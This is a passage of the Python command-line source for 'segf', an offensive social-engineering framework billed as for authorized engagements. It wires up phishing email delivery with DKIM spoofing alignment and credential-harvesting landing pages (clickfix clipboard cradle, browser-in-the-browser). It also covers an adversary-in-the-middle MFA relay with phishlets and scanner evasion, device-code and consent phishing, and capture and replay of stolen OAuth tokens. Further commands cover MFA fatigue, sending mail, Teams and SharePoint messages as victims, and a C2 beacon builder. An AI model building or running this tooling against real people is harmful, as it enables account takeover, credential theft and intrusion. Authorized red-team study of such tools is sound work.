                              refresh_token=token.get("refresh_token", ""),
                              id_token=token.get("id_token", ""),
                              token_type=token.get("token_type", "Bearer"),
                              expires_at=token.get("expires_at"),
                              scopes=token.get("scopes") or row.get("scopes", ""))
    _j({"token_id": row["id"], "status": "refreshed", "expires_at": token.get("expires_at"),
        "access": redact_secret(token.get("access_token", "")),
        "refresh": redact_secret(token.get("refresh_token", ""))})
    return 0


def cmd_oauth_revoke(args) -> int:
    from .identity.device import provider_for_row
    from .identity.providers import revoke_token
    scope = _scope(args)
    scope.check_live_authorization(args.authorization or "")
    scope.check_window()
    store = _store(args)
    row = _load_token_row(args, int(args.token_id))
    provider = provider_for_row(row, getattr(args, "endpoint_base", "") or "")
    secret = _secret_from_env(getattr(args, "client_secret_env", "") or "SEGF_OAUTH_CLIENT_SECRET")
    target = row.get("refresh_token") or row.get("access_token") or ""
    if not target:
        raise SystemExit("token row holds no token value to revoke")
    res = revoke_token(provider, row.get("client_id") or "", target, client_secret=secret,
                       proxies=getattr(args, "egress_proxy", "") or "")
    if res["ok"]:
        store.update_token_record(int(row["id"]), status="revoked", access_token="",
                                  refresh_token="", id_token="")
    _j({"token_id": row["id"], "revoke": res})
    return 0


def cmd_devicecode_start(args) -> int:
    from .identity.device import start_device_flows
    from .identity.providers import DEFAULT_SCOPES, MICROSOFT_PRESETS
    scope = _scope(args)
    scope.check_live_authorization(args.authorization or "")
    scope.check_window()
    client_id = args.client_id or ""
    if getattr(args, "preset", ""):
        preset = MICROSOFT_PRESETS.get(args.preset)
        if not preset:
            raise SystemExit(f"unknown --preset {args.preset!r}; presets: {', '.join(MICROSOFT_PRESETS)}")
        client_id = preset["client_id"]
    if not client_id:
        raise SystemExit("--client-id or --preset is required")
    provider_name = getattr(args, "provider", "microsoft") or "microsoft"
    scopes = list(getattr(args, "scope", []) or []) or DEFAULT_SCOPES.get(f"{provider_name}-device")
    secret = _secret_from_env(getattr(args, "client_secret_env", "") or "")
    egress = getattr(args, "egress_proxy", "") or os.environ.get("SEGF_EGRESS_PROXY", "")
    result = start_device_flows(
        _store(args), scope, args.campaign, provider_name=provider_name,
        client_id=client_id, tenant=getattr(args, "tenant", "common") or "common",
        okta_domain=getattr(args, "okta_domain", "") or "",
        endpoint_base=getattr(args, "endpoint_base", "") or "",
        scopes=scopes, limit=int(getattr(args, "limit", 0) or 0),
        client_secret=secret, egress_template=egress)
    _j(result)
    return 0


def cmd_devicecode_poll(args) -> int:
    from .identity.device import poll_device_flows
    scope = _scope(args)
    scope.check_live_authorization(args.authorization or "")
    scope.check_window()
    secret = _secret_from_env(getattr(args, "client_secret_env", "") or "")
    result = poll_device_flows(
        _store(args), scope, args.campaign, client_secret=secret,
        timeout=float(args.timeout) if getattr(args, "timeout", None) else None,
        endpoint_base=getattr(args, "endpoint_base", "") or "",
        playbook=getattr(args, "playbook", "") or "",
        playbook_authorization=args.authorization or "",
        playbook_live=bool(getattr(args, "playbook_live", False)))
    _j(result)
    return 0


def cmd_devicecode_status(args) -> int:
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    camp = store.campaign(args.campaign, int(eng["id"]))
    if not camp:
        raise SystemExit(f"campaign '{args.campaign}' not found")
    rows = [r for r in store.tokens(int(eng["id"]), int(camp["id"]))
            if (r.get("kind") or "").startswith("device")]
    _j([_token_summary(r) for r in rows])
    return 0


def cmd_tokenops_run(args) -> int:
    from .identity.postcapture import load_playbook, run_playbook
    scope = _scope(args)
    store = _store(args)
    row = _load_token_row(args, int(args.token_id))
    eng = _engagement(store, scope.engagement)
    if int(row["engagement_id"]) != int(eng["id"]):
        raise SystemExit("token row belongs to a different engagement than --scope")
    if not row.get("access_token") and not row.get("refresh_token"):
        raise SystemExit("token row holds no access/refresh token")
    spec = load_playbook(args.playbook)
    secret = _secret_from_env(getattr(args, "client_secret_env", "") or "SEGF_OAUTH_CLIENT_SECRET")
    egress = getattr(args, "egress_proxy", "") or os.environ.get("SEGF_EGRESS_PROXY", "")
    summary = run_playbook(store, scope, row, spec,
                           authorization=args.authorization or "",
                           live=bool(getattr(args, "live", False)),
                           proxies=egress,
                           endpoint_base=getattr(args, "endpoint_base", "") or "",
                           graph_base=getattr(args, "graph_base", "") or "",
                           gmail_base=getattr(args, "gmail_base", "") or "",
                           client_secret=secret,
                           overrides=_parse_sets(list(getattr(args, "set", []) or [])))
    if getattr(args, "out", ""):
        Path(args.out).write_text(json.dumps(summary, indent=2, ensure_ascii=False), encoding="utf-8")
    _j(summary)
    return 3 if summary.get("status") == "error" else 0


def cmd_tokenops_deliver(args) -> int:
    from .identity.postcapture import run_playbook
    scope = _scope(args)
    store = _store(args)
    row = _load_token_row(args, int(args.token_id))
    eng = _engagement(store, scope.engagement)
    if int(row["engagement_id"]) != int(eng["id"]):
        raise SystemExit("token row belongs to a different engagement than --scope")
    via = args.via
    scope.check_channel({"mail": "email", "calendar": "calendar",
                         "teams": "teams", "sharepoint": "sharepoint"}[via])
    step: dict[str, Any] = {"name": "deliver", "action": ""}
    if via == "mail":
        step.update(action="send_mail", to=list(args.to or []),
                    subject=args.subject or "Document", body_text=args.body or "",
                    body_html=args.body_html or "")
    elif via == "calendar":
        step.update(action="calendar_invite", subject=args.subject or "Meeting",
                    start=args.start or "", end=args.end or "",
                    attendees=list(args.to or []), body=args.body or "")
    elif via == "teams":
        step.update(action="teams_message", to=args.to[0] if args.to else "",
                    text_html=args.body_html or args.body or "")
    elif via == "sharepoint":
        step.update(action="sharepoint_invite", drive_id=args.drive_id or "",
                    item_id=args.item_id or "", to=list(args.to or []),
                    message=args.message or args.body or "", role=args.role or "read")
    secret = _secret_from_env(getattr(args, "client_secret_env", "") or "SEGF_OAUTH_CLIENT_SECRET")
    egress = getattr(args, "egress_proxy", "") or os.environ.get("SEGF_EGRESS_PROXY", "")
    summary = run_playbook(store, scope, row, {"name": f"deliver-{via}", "steps": [step]},
                           authorization=args.authorization or "",
                           live=bool(getattr(args, "live", False)), proxies=egress,
                           endpoint_base=getattr(args, "endpoint_base", "") or "",
                           graph_base=getattr(args, "graph_base", "") or "",
                           gmail_base=getattr(args, "gmail_base", "") or "",
                           client_secret=secret)
    _j(summary)
    return 3 if summary.get("status") == "error" else 0


def cmd_fatigue_run(args) -> int:
    from .identity.fatigue import run_fatigue
    scope = _scope(args)
    scope.check_live_authorization(args.authorization or "")
    scope.check_window()
    egress = getattr(args, "egress_proxy", "") or os.environ.get("SEGF_EGRESS_PROXY", "")
    result = run_fatigue(_store(args), scope, args.target_token,
                         okta_domain=getattr(args, "okta_domain", "") or "",
                         base_url=getattr(args, "base_url", "") or "",
                         count=int(getattr(args, "count", 5) or 5),
                         interval=float(getattr(args, "interval", 15.0) or 15.0),
                         poll_timeout=float(getattr(args, "poll_timeout", 30.0) or 30.0),
                         proxies=egress)
    _j(result)
    return 0


# --------------------------------------------------------------------------- autonomy (1.3)
def _thread_summary(store: Store, row: dict) -> dict:
    person = store.person(int(row["person_id"])) if row.get("person_id") else {}
    return {"id": row["id"], "email": (person or {}).get("email", ""),
            "objective": row.get("objective", ""), "state": row.get("state", ""),
            "status": row.get("status", ""), "channel_seq": row.get("channel_seq", ""),
            "compliance": float(row.get("compliance") or 0),
            "skepticism": float(row.get("skepticism") or 0),
            "critic_blocks": row.get("critic_blocks", 0),
            "created_at": row.get("created_at"), "updated_at": row.get("updated_at")}


def _autonomy_orchestrator(args, drivers: dict, *, store: Store | None = None):
    from .autonomy.orchestrator import Orchestrator, OrchestratorConfig
    scope = _scope(args)
    cfg = OrchestratorConfig(
        landing_base=getattr(args, "base_url", "") or "http://127.0.0.1:8080",
        sender_domain=getattr(args, "sender_domain", "") or "it-service.example",
        min_interval_minutes=float(getattr(args, "min_interval_minutes", 240) or 240),
        device_client_id=getattr(args, "device_client_id", "") or "",
        device_provider_name=getattr(args, "device_provider", "microsoft") or "microsoft",
        device_tenant=getattr(args, "device_tenant", "common") or "common",
        device_okta_domain=getattr(args, "device_okta_domain", "") or "",
        device_endpoint_base=getattr(args, "device_endpoint_base", "") or "",
        consent_client_id=getattr(args, "consent_client_id", "") or "",
        consent_redirect_uri=getattr(args, "consent_redirect_uri", "") or "",
    )
    return Orchestrator(store or _store(args), scope, drivers, cfg)


def _autonomy_drivers(args, scope, store: Store, *, live: bool) -> dict:
    from .autonomy.channels import (
        DryRunDriver, EmailDriver, SimulatorDriver, TeamsDriver, VoiceScriptDriver, WebhookDriver,
    )
    drivers: dict = {}
    if getattr(args, "simulate", ""):
        from .autonomy.channels import load_simulator
        drivers["email"] = load_simulator(args.simulate)
    else:
        dkim = None
        if getattr(args, "dkim_key", ""):
            from .net.dkim import DKIMSigner
            dkim = DKIMSigner(domain=getattr(args, "sender_domain", "") or "it-service.example",
                              selector=getattr(args, "dkim_selector", "s1"),
                              private_key_pem=Path(args.dkim_key).read_bytes())
        sender_domain = getattr(args, "sender_domain", "") or "it-service.example"
        drivers["email"] = EmailDriver(
            smtp_config={"host": getattr(args, "smtp_host", "127.0.0.1"),
                         "port": int(getattr(args, "smtp_port", 25) or 25),
                         "user": getattr(args, "smtp_user", "") or "",
                         "password_env": getattr(args, "smtp_password_env", "") or "",
                         "security": getattr(args, "smtp_security", "none") or "none",
                         "helo": getattr(args, "helo", "") or ""},
            from_addr=getattr(args, "from_addr", "") or f"it-service@{sender_domain}",
            dkim=dkim,
            imap_host=getattr(args, "imap_host", "") or "",
            imap_user=getattr(args, "imap_user", "") or "",
            imap_password_env=getattr(args, "imap_password_env", "") or "")
    if os.environ.get(getattr(args, "chat_webhook_env", "SEGF_CHAT_WEBHOOK") or ""):
        drivers["chat"] = WebhookDriver(url_env=getattr(args, "chat_webhook_env", "SEGF_CHAT_WEBHOOK"))
    if int(getattr(args, "teams_token_id", 0) or 0):
        from .identity.device import provider_for_row
        from .identity.postcapture import ensure_fresh_token

        row = _load_token_row(args, int(args.teams_token_id))
        row = ensure_fresh_token(store, row, proxies=os.environ.get("SEGF_EGRESS_PROXY", ""))
        _ = provider_for_row
        drivers["teams"] = TeamsDriver(access_token=row.get("access_token") or "")
        drivers.setdefault("chat", drivers["teams"])
    if "voice" in (scope.channels or []):
        drivers["voice"] = VoiceScriptDriver()
    if not live:
        drivers = {k: (v if isinstance(v, SimulatorDriver) else DryRunDriver(v))
                   for k, v in drivers.items()}
    return drivers


def cmd_autonomy_init_thread(args) -> int:
    _scope(args)  # validate the RoE loads; planning itself sends nothing
    store = _store(args)
    orch = _autonomy_orchestrator(args, {}, store=store)
    thread = orch.create_thread(args.campaign, args.email, args.objective,
                                context_hint=getattr(args, "context", "") or "")
    summary = _thread_summary(store, thread)
    plan = thread.get("_plan") or {}
    summary["pretext"] = plan.get("pretext_id", "")
    summary["steps"] = [s.get("step") for s in plan.get("steps") or []]
    summary["infra_requirements"] = plan.get("infra_requirements") or []
    _j(summary)
    return 0


def cmd_autonomy_run(args) -> int:
    scope = _scope(args)
    store = _store(args)
    live = bool(getattr(args, "live", False))
    if live:
        scope.check_live_authorization(getattr(args, "authorization", "") or "")
        scope.check_window()
    drivers = _autonomy_drivers(args, scope, store, live=live)
    orch = _autonomy_orchestrator(args, drivers, store=store)
    summary = orch.run(max_cycles=int(getattr(args, "cycles", 20) or 20),
                       interval_seconds=float(getattr(args, "interval", 60) or 60))
    summary["live"] = live
    _j(summary)
    return 0


def cmd_autonomy_status(args) -> int:
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    rows = store.threads(int(eng["id"]))
    _j([_thread_summary(store, r) for r in rows])
    return 0


def cmd_autonomy_thread(args) -> int:
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    row = store.thread(int(args.id))
    if not row or int(row["engagement_id"]) != int(eng["id"]):
        raise SystemExit(f"thread {args.id} not found in engagement")
    detail = _thread_summary(store, row)
    detail["persona"] = json.loads(row.get("persona") or "{}")
    detail["plan"] = json.loads(row.get("plan") or "{}")
    detail["state_history"] = json.loads(row.get("state_history") or "[]")
    detail["facts"] = {f["key"]: f["value"] for f in store.facts(int(row["id"]))}
    detail["touches"] = [{k: t.get(k) for k in ("id", "step", "state", "channel", "direction",
                                                "subject", "status", "scheduled_at", "sent_at", "detail")}
                         for t in store.touches(int(row["id"]))]
    events = []
    for e in store.autonomy_events(int(eng["id"]), thread_id=int(row["id"]), limit=100):
        ev = dict(e)
        try:
            ev["payload"] = json.loads(ev.get("payload") or "{}")
        except Exception:
            pass
        events.append(ev)
    detail["events"] = list(reversed(events))
    _j(detail)
    return 0


def cmd_autonomy_inject(args) -> int:
    store = _store(args)
    orch = _autonomy_orchestrator(args, {}, store=store)
    updated = orch.inject(int(args.thread), args.text,
                          channel=getattr(args, "channel", "email") or "email",
                          actor=getattr(args, "from_addr", "") or "")
    if updated is None:
        raise SystemExit(f"thread {args.thread} not found")
    _j(_thread_summary(store, updated))
    return 0


def cmd_autonomy_abort(args) -> int:
    store = _store(args)
    orch = _autonomy_orchestrator(args, {}, store=store)
    orch.abort_thread(int(args.thread), getattr(args, "reason", "") or "operator abort")
    _j(_thread_summary(store, store.thread(int(args.thread))))
    return 0


def cmd_autonomy_ingest_osint(args) -> int:
    """Continuous-ingestion step: run collectors, entity-resolve into the
    engagement store (upsert by email merges duplicates across sources),
    and log an autonomy event per source. Run it on a schedule (cron/systemd
    timer) for a continuous feed; each run is fully scope-gated by the
    collectors themselves."""
    from .recon.collect import dns_inventory, github_commit_emails, scrape_site, subdomains_crtsh
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    eid = int(eng["id"])
    before = {p["email"] for p in store.people(eid)}
    summary: dict[str, Any] = {"domain": args.domain, "sources": {}}
    inv = dns_inventory(args.domain, scope)
    summary["sources"]["dns"] = {k: (len(v) if isinstance(v, (list, dict)) else v)
                                 for k, v in (inv or {}).items() if k in ("mx", "spf", "dmarc", "a", "aaaa", "txt")}
    store.add_autonomy_event(eid, "osint_ingested", source="dns",
                             payload={"domain": args.domain})
    subs = subdomains_crtsh(args.domain, scope)
    for name in subs:
        store.add_asset(eid, "host", name)
    summary["sources"]["crtsh_subdomains"] = len(subs)
    store.add_autonomy_event(eid, "osint_ingested", source="crtsh",
                             payload={"domain": args.domain, "count": len(subs)})
    if getattr(args, "scrape_url", ""):
        result = scrape_site(args.scrape_url, scope, max_pages=int(getattr(args, "max_pages", 12) or 12))
        for email in result.get("emails") or []:
            store.upsert_person(eid, email, source="web-auto")
        summary["sources"]["scrape_emails"] = len(result.get("emails") or [])
        store.add_autonomy_event(eid, "osint_ingested", source="scrape",
                                 payload={"url": args.scrape_url,
                                          "count": len(result.get("emails") or [])})
    if getattr(args, "github_org", ""):
        token = os.environ.get("GITHUB_TOKEN") or None
        commits = github_commit_emails(args.github_org, getattr(args, "github_repo", "") or "", token=token)
        added = 0
        for c in commits or []:
            email = (c.get("email") or "").strip().lower() if isinstance(c, dict) else ""
            if email and "@" in email:
                store.upsert_person(eid, email, name=str(c.get("name") or ""), source="github-auto")
                added += 1
        summary["sources"]["github_commit_emails"] = added
        store.add_autonomy_event(eid, "osint_ingested", source="github",
                                 payload={"org": args.github_org, "count": added})
    after = {p["email"] for p in store.people(eid)}
    summary["new_people"] = len(after - before)
    summary["total_people"] = len(after)
    _j(summary)
    return 0


def cmd_autonomy_suggest(args) -> int:
    """Trust-graph entry-point suggestions: rank people, map crown-jewel
    paths, and recommend an objective per entry point."""
    from .recon.graph import attack_path, build_edges, rank
    scope = _scope(args)
    store = _store(args)
    eng = _engagement(store, scope.engagement)
    people = store.people(int(eng["id"]))
    scores = rank(people)
    edges = build_edges(people)
    try:
        paths = attack_path(people, scores, edges)
    except Exception:
        paths = []
    by_email = {p["email"]: p for p in people}
    out = []
    for s in scores[: int(getattr(args, "top", 10) or 10)]:
        person = by_email.get(s.email) or {}
        dept_text = f"{person.get('dept', '')} {person.get('title', '')}".lower()
        if any(k in dept_text for k in ("finance", "payroll", "accounts", "billing")):
            objective = "consent"
        elif any(k in dept_text for k in ("helpdesk", "help desk", "service desk", "it ", "identity")):
            objective = "device_code"
        else:
            objective = "credential"
        entry = s.as_dict()
        entry.update({"name": person.get("name", ""), "title": person.get("title", ""),
                      "dept": person.get("dept", ""), "recommended_objective": objective})
        out.append(entry)
    _j({"entry_points": out, "attack_paths": paths[:5]})
    return 0


def cmd_beacon_cs(args) -> int:
    from .c2.csbeacon import compile_cs_beacon, write_cs_beacon
    from .c2.protocol import psk_from
    psk = os.environ.get(args.psk_env, "") if getattr(args, "psk_env", "") else args.psk
    if not psk:
        raise SystemExit(f"environment variable {args.psk_env} is not set")
    out = write_cs_beacon(args.out, args.url, psk_from(psk), interval=args.interval,
                          jitter=args.jitter, kill_hours=args.kill_hours)
    result = {"beacon_cs": str(out), "url": args.url, "interval": args.interval}
    if getattr(args, "exe", ""):
        exe = compile_cs_beacon(out, args.exe, csc=getattr(args, "csc", "") or None)
        result["beacon_exe"] = str(exe)
    _j(result)
    return 0


# --------------------------------------------------------------------------- report
def cmd_report(args) -> int:
    from .report.report import gather, render_graph, render_html, render_json
    store = _store(args)
    data = gather(store, args.engagement)
    files = {}
    if args.out:
        files["html"] = str(render_html(data, args.out))
    if args.json_out:
        files["json"] = str(render_json(data, args.json_out))
    if args.graph_dir:
        files.update(render_graph(data, args.graph_dir))
    if not files:
        _j({"engagement": args.engagement, "campaigns": data["campaigns"],
            "sessions": len(data["sessions"]), "tasks": len(data["tasks"])})
    else:
        _j(files)
    return 0


def cmd_stats(args) -> int:
    from .report.report import gather
    scope = _scope(args)
    data = gather(_store(args), scope.engagement)
    totals = {
        "engagement": scope.engagement,
        "people": len(data["people"]),
        "campaigns": len(data["campaigns"]),
        "sent": sum(c["sent"] for c in data["campaigns"]),
        "clicked": sum(c["clicked"] for c in data["campaigns"]),
        "credentials": sum(c["creds"] for c in data["campaigns"]),
        "mfa_relays": sum(c["mfa"] for c in data["campaigns"]),
        "oauth_tokens": len(data.get("tokens", [])),
        "oauth_captures": sum(c.get("tokens", 0) for c in data["campaigns"]),
        "c2_sessions": len(data["sessions"]),
        "c2_tasks_done": sum(1 for t in data["tasks"] if t["status"] == "done"),
    }
    _j(totals)
    return 0


# --------------------------------------------------------------------------- parser
def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="segf", description="SEF — an authorized social engineering engagement framework")
    p.add_argument("--db", default=None, help="SQLite path (default ~/.segf/segf.db)")
    p.add_argument("--scope", default=None, help="signed rules-of-engagement JSON")
    sub = p.add_subparsers(dest="cmd")

    def add(name, fn, **kw):
        sp = sub.add_parser(name, **kw)
        sp.set_defaults(func=fn)
        return sp

    # engage / scope
    add("scope-show", cmd_scope_show, help="validate and print a scope file")
    add("engage-create", cmd_engage_create, help="register an engagement from --scope")
    add("engage-list", cmd_engage_list, help="list engagements")

    # recon
    rp = sub.add_parser("recon", help="collection")
    rsp = rp.add_subparsers(dest="recon_cmd")
    def radd(name, fn, **kw):
        x = rsp.add_parser(name, **kw); x.set_defaults(func=fn); return x
    x = radd("dns", cmd_recon_dns); x.add_argument("domain"); x.add_argument("--out")
    x = radd("subdomains", cmd_recon_subdomains); x.add_argument("domain")
    x = radd("scrape", cmd_recon_scrape); x.add_argument("url"); x.add_argument("--max-pages", type=int, default=12)
    x = radd("github", cmd_recon_github); x.add_argument("org")
    x = radd("import-csv", cmd_recon_import_csv); x.add_argument("csv")
    x = radd("verify", cmd_recon_verify); x.add_argument("emails", nargs="*")
    x.add_argument("--file"); x.add_argument("--catchall", nargs="*")
    x.add_argument("--per-minute", type=float, default=12); x.add_argument("--max-probes", type=int, default=500)
    x = radd("pattern", cmd_recon_pattern); x.add_argument("domain")
    x.add_argument("--known", nargs="*", default=[]); x.add_argument("--names", nargs="*", default=[])
    x.add_argument("--max-candidates", type=int, default=40)

    x = add("score", cmd_score, help="rank people and persist scores")
    x.add_argument("--top", type=int, default=50); x.add_argument("--out")

    # pretext
    pp = sub.add_parser("pretext", help="pretext library")
    psp = pp.add_subparsers(dest="pretext_cmd")
    def padd(name, fn, **kw):
        y = psp.add_parser(name, **kw); y.set_defaults(func=fn); return y
    y = padd("list", cmd_pretext_list); y.add_argument("--channel")
    y = padd("show", cmd_pretext_show); y.add_argument("id")
    y = padd("preview", cmd_pretext_preview, help="render one draft (data only)")
    y.add_argument("id"); y.add_argument("--company", default="Acme Holdings")
    y.add_argument("--sender-domain", default="it-service.example")
    y.add_argument("--out-dir"); y.add_argument("--person-name"); y.add_argument("--person-email")
    y = padd("lint", cmd_pretext_lint); y.add_argument("--subject"); y.add_argument("--body"); y.add_argument("--file")

    # campaigns
    cp = sub.add_parser("campaign", help="campaigns")
    csp = cp.add_subparsers(dest="campaign_cmd")
    def cadd(name, fn, **kw):
        z = csp.add_parser(name, **kw); z.set_defaults(func=fn); return z
    z = cadd("create", cmd_campaign_create); z.add_argument("name"); z.add_argument("--pretext", required=True); z.add_argument("--landing-base", default="")
    cadd("list", cmd_campaign_list)
    z = cadd("targets", cmd_campaign_targets); z.add_argument("name")
    z.add_argument("--base-url", default="http://127.0.0.1:8080"); z.add_argument("--limit", type=int, default=0); z.add_argument("--min-score", type=float, default=0)

    # phish
    php = sub.add_parser("phish", help="delivery")
    phsp = php.add_subparsers(dest="phish_cmd")
    def phadd(name, fn, **kw):
        w = phsp.add_parser(name, **kw); w.set_defaults(func=fn); return w
    w = phadd("preview", cmd_phish_preview); w.add_argument("name"); w.add_argument("--out-dir", required=True)
    w.add_argument("--base-url", default="http://127.0.0.1:8080"); w.add_argument("--limit", type=int, default=5)
    w.add_argument("--sender-domain", default="")
    mc = add("mail-check", cmd_mail_check, help="sender-domain SPF/DMARC/DKIM preflight")
    mc.add_argument("domain"); mc.add_argument("--selector", default=""); mc.add_argument("--dkim-domain", default="")
    w = phadd("send", cmd_phish_send, help="dry-run unless --live + --authorization matches the RoE")
    w.add_argument("name"); w.add_argument("--base-url", default="http://127.0.0.1:8080")
    w.add_argument("--smtp-host", default="127.0.0.1"); w.add_argument("--smtp-port", type=int, default=25)
    w.add_argument("--smtp-user"); w.add_argument("--smtp-password")
    w.add_argument("--smtp-security", default="none", choices=["none", "starttls", "ssl"])
    w.add_argument("--helo"); w.add_argument("--mail-from"); w.add_argument("--reply-to")
    w.add_argument("--authorization"); w.add_argument("--live", action="store_true", help="actually deliver (requires matching --authorization)")
    w.add_argument("--limit", type=int, default=0)
    w.add_argument("--sender-domain", default="", help="operator domain for From/DKIM alignment (required for live sends unless --dkim-domain/--mail-from set)")
    w.add_argument("--direct-mx", action="store_true", help="deliver direct to recipient MX:25 instead of the configured relay")
    w.add_argument("--strict-mail", action="store_true", help="abort live send if sender-domain preflight reports issues")
    w.add_argument("--smtp-password-env", default="", help="env var holding the relay password")
    w.add_argument("--dkim-key"); w.add_argument("--dkim-domain", default=""); w.add_argument("--dkim-selector", default="s1")
    w = phadd("links", cmd_phish_links); w.add_argument("name"); w.add_argument("--base-url", required=True); w.add_argument("--out", required=True)

    # landing
    x = add("landing-serve", cmd_landing_serve, help="serve the credential landing pages")
    x.add_argument("--campaign", required=True); x.add_argument("--engagement", default="")
    x.add_argument("--host", default="127.0.0.1"); x.add_argument("--port", type=int, default=8080)
    x.add_argument("--base-url", default=""); x.add_argument("--brand", default="Contoso"); x.add_argument("--product", default="Workplace")
    x.add_argument("--theme", default="login", choices=["login", "doc", "clickfix", "device", "bitb"]); x.add_argument("--mode", default="store", choices=["store", "relay"])
    x.add_argument("--redirect-after", default=""); x.add_argument("--education-url", default="")
    x.add_argument("--accent", default="#0f6cbd"); x.add_argument("--cert"); x.add_argument("--key")
    x.add_argument("--doc-name", default="Shared document.pdf"); x.add_argument("--doc-title", default="Document preview")
    x.add_argument("--doc-intro", default=""); x.add_argument("--doc-body", default=""); x.add_argument("--doc-owner", default="Project Office")
    x.add_argument("--trust-proxy", action="store_true", help="honour X-Forwarded-For (Caddy/nginx in front)")
    x.add_argument("--block-scanners", action="store_true", help="serve benign 404 to mail-gateway URL scanners")
    x.add_argument("--idp", default="generic", choices=["generic", "microsoft", "okta", "google"], help="IdP skin preset")
    x.add_argument("--clickfix-command", default="", help="theme=clickfix clipboard cradle ({token} substituted per target)")
    x.add_argument("--clickfix-os", default="windows", choices=["windows", "macos"])
    x.add_argument("--bitb-url", default="", help="theme=bitb fake address-bar text (real IdP URL)")
    x.add_argument("--idp-base", default="", help="IdP endpoint base override for /oauth/callback consent redemption")

    # aitm
    ap = sub.add_parser("aitm", help="AiTM MFA relay")
    asp = ap.add_subparsers(dest="aitm_cmd")
    def aadd(name, fn, **kw):
        v = asp.add_parser(name, **kw); v.set_defaults(func=fn); return v
    v = aadd("cert", cmd_aitm_cert); v.add_argument("host"); v.add_argument("--out-dir", required=True); v.add_argument("--days", type=int, default=90)
    v = aadd("serve", cmd_aitm_serve)
    v.add_argument("--upstream", required=True); v.add_argument("--public-base", required=True)
    v.add_argument("--host", default="0.0.0.0"); v.add_argument("--port", type=int, default=8443)
    v.add_argument("--engagement"); v.add_argument("--campaign"); v.add_argument("--cert"); v.add_argument("--key")
    v.add_argument("--gen-cert"); v.add_argument("--no-verify-upstream", action="store_true")
    v.add_argument("--upstream-map", default="", help="public=upstream,... for multi-host IdPs (M365/Okta)")
    v.add_argument("--trust-proxy", action="store_true", help="honour X-Forwarded-For (Caddy in front)")
    v.add_argument("--behind-proxy", action="store_true", help="Caddy/nginx terminates LE TLS in front; no local cert needed")
    v.add_argument("--phishlet", default="", help="phishlet name (microsoft|okta|google) or JSON path: sub-filters + token extractors")
    v.add_argument("--egress-proxy", default="", help="geo-matched egress proxy URL template ({country}/{city}/{session}); env SEGF_EGRESS_PROXY")
    v.add_argument("--authorization", required=True, help="RoE reference; --scope is also required (root option, before the subcommand)")
    v = aadd("replay", cmd_aitm_replay)
    v.add_argument("--upstream", default="https://login.microsoftonline.com"); v.add_argument("--public-base", default="http://127.0.0.1:8443")
    v.add_argument("--engagement"); v.add_argument("--campaign"); v.add_argument("--ip")
    v.add_argument("--egress-proxy", default="")
    v.add_argument("--authorization", default="", help="RoE reference (required with --scope; replays are live IdP actions)")

    # oauth / devicecode / tokenops / fatigue
    op = sub.add_parser("oauth", help="OAuth token operations (device code, consent grants)")
    osp = op.add_subparsers(dest="oauth_cmd")
    def oadd(name, fn, **kw):
        y = osp.add_parser(name, **kw); y.set_defaults(func=fn); return y
    oadd("presets", cmd_oauth_presets, help="first-party client presets + default scopes")
    y = oadd("app-manifest", cmd_oauth_app_manifest, help="Entra app-registration manifest for your consent app")
    y.add_argument("--name", default="SEF TokenOps"); y.add_argument("--redirect-uri", default=""); y.add_argument("--out")
    def _provider_args(y):
        y.add_argument("--provider", default="microsoft", choices=["microsoft", "google", "okta"])
        y.add_argument("--tenant", default="common", help="Entra tenant alias/guid (or Okta auth-server id)")
        y.add_argument("--okta-domain", default=""); y.add_argument("--endpoint-base", default="")
        return y
    y = oadd("consent-link", cmd_oauth_consent_link, help="build a PKCE consent URL (optionally bound to a target token)")
    _provider_args(y); y.add_argument("--client-id", required=True); y.add_argument("--redirect-uri", default="")
    y.add_argument("--callback-base", default=""); y.add_argument("--scope", action="append", default=[])
    y.add_argument("--login-hint", default=""); y.add_argument("--campaign", default=""); y.add_argument("--target-token", default="")
    y = oadd("consent-redeem", cmd_oauth_consent_redeem, help="exchange a consent code for tokens (--flow-id persists them)")
    _provider_args(y); y.add_argument("--flow-id", type=int, default=0); y.add_argument("--code", required=True)
    y.add_argument("--client-id", default=""); y.add_argument("--redirect-uri", default="")
    y.add_argument("--code-verifier", default=""); y.add_argument("--scope", action="append", default=[])
    y.add_argument("--campaign", default="", help="optionally bind a manual redeem to a campaign")
    y.add_argument("--client-secret-env", default="SEGF_OAUTH_CLIENT_SECRET"); y.add_argument("--egress-proxy", default="")
    y.add_argument("--authorization", required=True)
    y = oadd("tokens", cmd_oauth_tokens, help="list captured token rows (redacted)")
    y.add_argument("--campaign", default="")
    y = oadd("refresh", cmd_oauth_refresh, help="refresh a captured grant by token-row id")
    y.add_argument("--token-id", type=int, required=True); y.add_argument("--endpoint-base", default="")
    y.add_argument("--client-secret-env", default="SEGF_OAUTH_CLIENT_SECRET"); y.add_argument("--egress-proxy", default="")
    y.add_argument("--authorization", required=True)
    y = oadd("revoke", cmd_oauth_revoke, help="revoke a captured grant (teardown)")
    y.add_argument("--token-id", type=int, required=True); y.add_argument("--endpoint-base", default="")
    y.add_argument("--client-secret-env", default="SEGF_OAUTH_CLIENT_SECRET"); y.add_argument("--egress-proxy", default="")
    y.add_argument("--authorization", required=True)

    dcp = sub.add_parser("devicecode", help="device-code phishing flows")
    dcsp = dcp.add_subparsers(dest="devicecode_cmd")
    def dcadd(name, fn, **kw):
        z = dcsp.add_parser(name, **kw); z.set_defaults(func=fn); return z
    z = dcadd("start", cmd_devicecode_start, help="mint a device code per campaign target")
    _provider_args(z); z.add_argument("--campaign", required=True)
    z.add_argument("--client-id", default=""); z.add_argument("--preset", default="", choices=["", "office"])
    z.add_argument("--scope", action="append", default=[]); z.add_argument("--limit", type=int, default=0)
    z.add_argument("--client-secret-env", default=""); z.add_argument("--egress-proxy", default="")
    z.add_argument("--authorization", required=True)
    z = dcadd("poll", cmd_devicecode_poll, help="poll pending flows; store tokens on consent")
    z.add_argument("--campaign", required=True); z.add_argument("--timeout", type=float, default=0)
    z.add_argument("--endpoint-base", default=""); z.add_argument("--client-secret-env", default="")
    z.add_argument("--playbook", default=""); z.add_argument("--playbook-live", action="store_true")
    z.add_argument("--authorization", required=True)
    z = dcadd("status", cmd_devicecode_status, help="flow/token status for a campaign")
    z.add_argument("--campaign", required=True)

    top_ = sub.add_parser("tokenops", help="post-capture operations with captured tokens")
